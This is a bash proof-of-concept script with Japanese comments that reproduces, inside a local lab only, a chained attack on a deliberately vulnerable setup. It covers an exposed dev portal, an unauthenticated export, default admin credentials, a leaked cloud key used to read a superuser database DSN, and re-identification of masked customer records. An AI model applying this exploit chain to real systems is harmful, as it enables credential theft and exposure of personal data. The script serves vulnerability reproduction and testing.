#!/usr/bin/env bash
# main ブランチ（脆弱構成）で、4つの層の問題がつながって「開発環境 → 本番クラウド → 本番 DB」へ届くことを再現する。
# 127.0.0.1 の自分のラボだけを対象にする。第三者のシステムには絶対に実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-20500}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for the lab gateway (${BASE_URL}/healthz) ==="
ready_ok=0
for _ in $(seq 1 40); do
  code="$(curl -sS -m 2 -o "$TMP_DIR/healthz.json" -w '%{http_code}' "${BASE_URL}/healthz" 2>/dev/null || true)"
  if [[ "$code" == "200" ]]; then
    if python3 - "$TMP_DIR/healthz.json" <<'PY'
import json, pathlib, sys
try:
    d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
except Exception:
    sys.exit(1)
sys.exit(0 if d.get("service") == "jusnity-lab-d12-gateway" else 1)
PY
    then
      ready_ok=1
      break
    fi
    echo "ERROR: another service (not jusnity-lab-d12-gateway) answers on ${BASE_URL}. Stop it or set LAB_PORT." >&2
    exit 1
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-d12-gateway did not become ready on ${BASE_URL}" >&2
  exit 1
fi

cloud_ok=0
for _ in $(seq 1 30); do
  if curl -fsS -m 2 "${BASE_URL}/cloud/v1/health" 2>/dev/null | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d12-cloud-api" else 1)' 2>/dev/null; then
    cloud_ok=1
    break
  fi
  sleep 1
done
if [[ "$cloud_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-d12-cloud-api did not become ready behind the gateway" >&2
  exit 1
fi

echo "=== [1] Layer 1: the development portal is reachable from the external entry point ==="
dev_reachable=0
for _ in $(seq 1 30); do
  code="$(curl -sS -m 2 -o "$TMP_DIR/dev_ready.json" -w '%{http_code}' "${BASE_URL}/dev/ready" 2>/dev/null || true)"
  if [[ "$code" == "200" ]] && python3 -c 'import sys,json; d=json.load(open(sys.argv[1])); sys.exit(0 if d.get("service")=="jusnity-lab-d12-dev-portal" and d.get("dev_rows")==6 else 1)' "$TMP_DIR/dev_ready.json" 2>/dev/null; then
    dev_reachable=1
    break
  fi
  sleep 1
done
if [[ "$dev_reachable" -ne 1 ]]; then
  echo "FAIL: the development portal is not reachable via ${BASE_URL}/dev/ (expected on vulnerable main)" >&2
  exit 1
fi
echo "REPRODUCED Layer 1: ${BASE_URL}/dev/ready answers as jusnity-lab-d12-dev-portal (development environment exposed at the edge)."

echo "=== [2] Layer 2: unauthenticated export API and the admin page behind a shared fixed Basic credential ==="
export_code="$(curl -sS -m 5 -o "$TMP_DIR/export.json" -w '%{http_code}' "${BASE_URL}/dev/api/records/export")"
records_code="$(curl -sS -m 5 -o "$TMP_DIR/records_noauth.json" -w '%{http_code}' "${BASE_URL}/dev/api/records")"
admin_code="$(curl -sS -m 5 -o "$TMP_DIR/admin.json" -w '%{http_code}' -u 'devadmin:devadmin' "${BASE_URL}/dev/admin/config")"
if [[ "$export_code" != "200" || "$records_code" != "401" || "$admin_code" != "200" ]]; then
  echo "FAIL: expected export=200 records(no auth)=401 admin(devadmin)=200, got ${export_code}/${records_code}/${admin_code}" >&2
  exit 1
fi

python3 - "$TMP_DIR/export.json" "$TMP_DIR/admin.json" "$TMP_DIR/cloud_key.txt" <<'PY'
import json, pathlib, sys
exp = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
adm = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
items = exp.get("items") or []
if len(items) != 6:
    sys.exit(f"FAIL: export expected 6 rows, got {len(items)}")
for col in ("prod_member_code", "login_name", "postal_code", "member_status"):
    if any(col not in x for x in items):
        sys.exit(f"FAIL: export rows are missing column {col}")
key = adm.get("prod_cloud_access_key") or ""
if not key.startswith("lab_ck_"):
    sys.exit("FAIL: admin page did not show a production cloud access key")
pathlib.Path(sys.argv[3]).write_text(key, encoding="utf-8")
print(f"REPRODUCED Layer 2: export API returned {len(items)} rows without authentication, "
      f"and the admin page (shared Basic credential) showed the production cloud key '{key[:12]}...'.")
PY
CLOUD_KEY="$(cat "$TMP_DIR/cloud_key.txt")"

echo "=== [3] Layer 3: the leaked cloud key has '*' scope, the vault holds a SUPERUSER DSN, and the dev role can read prod ==="
whoami_code="$(curl -sS -m 5 -o "$TMP_DIR/whoami.json" -w '%{http_code}' -H "Authorization: Bearer ${CLOUD_KEY}" "${BASE_URL}/cloud/v1/whoami")"
secret_code="$(curl -sS -m 5 -o "$TMP_DIR/secret.json" -w '%{http_code}' -H "Authorization: Bearer ${CLOUD_KEY}" "${BASE_URL}/cloud/v1/secrets/prod-db-ops")"
if [[ "$whoami_code" != "200" || "$secret_code" != "200" ]]; then
  echo "FAIL: expected whoami=200 and secrets/prod-db-ops=200 with the leaked key, got ${whoami_code}/${secret_code}" >&2
  exit 1
fi
python3 - "$TMP_DIR/whoami.json" "$TMP_DIR/secret.json" "$TMP_DIR/dsn.txt" <<'PY'
import json, pathlib, sys
from urllib.parse import urlsplit, urlunsplit
who = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
sec = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
if "*" not in (who.get("scopes") or []):
    sys.exit(f"FAIL: expected '*' scope on the leaked key, got {who.get('scopes')}")
dsn = ((sec.get("value") or {}).get("dsn")) or ""
u = urlsplit(dsn)
if u.scheme != "postgresql" or not u.username or not u.password:
    sys.exit("FAIL: secret prod-db-ops did not contain a PostgreSQL DSN")
# 攻撃者が本番 DB に届く経路そのものは公表されていないため、DB コンテナ内から TCP（パスワード認証）で資格情報の有効性と権限を確かめる
local = urlunsplit((u.scheme, f"{u.username}:{u.password}@127.0.0.1:5432", u.path, "", ""))
pathlib.Path(sys.argv[3]).write_text(local, encoding="utf-8")
print(f"REPRODUCED Layer 3a: leaked key principal='{who.get('principal')}' scopes={who.get('scopes')} read the vault secret for role '{u.username}'.")
PY
PROD_DSN="$(cat "$TMP_DIR/dsn.txt")"

docker compose exec -T db psql -U postgres -d lab_prod -tAc "SELECT 1" > "$TMP_DIR/sock.txt"
if [[ "$(tr -d '[:space:]' < "$TMP_DIR/sock.txt")" != "1" ]]; then
  echo "FAIL: could not run psql inside the db container" >&2
  exit 1
fi
ops_out="$(docker compose exec -T db psql "$PROD_DSN" -tA -F '|' -c "SELECT (SELECT rolsuper FROM pg_roles WHERE rolname = current_user), (SELECT count(*) FROM customers), (SELECT phone FROM customers WHERE member_code = 'PM-100001')")"
if [[ "$(echo "$ops_out" | tr -d '[:space:]')" != "t|6|090-0000-0011" ]]; then
  echo "FAIL: expected the vault DSN to log in as SUPERUSER and read 6 production customers, got '${ops_out}'" >&2
  exit 1
fi
dev_prod_out="$(docker compose exec -T db psql "postgresql://lab_dev_app:lab_dev_app_demo_pw@127.0.0.1:5432/lab_prod" -tA -c "SELECT count(*) FROM customers")"
if [[ "$(echo "$dev_prod_out" | tr -d '[:space:]')" != "6" ]]; then
  echo "FAIL: expected the development role to read production customers, got '${dev_prod_out}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 3b: the vault DSN logs in as SUPERUSER (6 production customers readable) and the dev role lab_dev_app can also read lab_prod.customers."

echo "=== [4] Layer 4: masked development copy can be re-identified against production, and withdrawn members remain ==="
docker compose exec -T db psql -U postgres -d lab_prod -tA -F '|' -c "SELECT member_code, login_name FROM customers ORDER BY member_code" > "$TMP_DIR/prod_keys.txt"
python3 - "$TMP_DIR/export.json" "$TMP_DIR/prod_keys.txt" <<'PY'
import json, pathlib, sys
items = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))["items"]
prod = {}
for line in pathlib.Path(sys.argv[2]).read_text(encoding="utf-8").splitlines():
    if "|" in line:
        code, login = line.strip().split("|", 1)
        prod[code] = login
joined = [x for x in items if prod.get(x.get("prod_member_code")) == x.get("login_name")]
withdrawn = [x for x in items if x.get("member_status") == "withdrawn"]
masked = all(x.get("masked_name") == "＊＊ ＊＊" for x in items)
if len(prod) != 6 or len(joined) != 6 or len(withdrawn) != 2 or not masked:
    sys.exit(f"FAIL: expected 6 re-identifiable rows and 2 withdrawn rows, got joined={len(joined)} withdrawn={len(withdrawn)} masked={masked}")
print(f"REPRODUCED Layer 4: names are masked, but all {len(joined)} dev rows join back to production by member_code/login_name, and {len(withdrawn)} withdrawn members remain.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
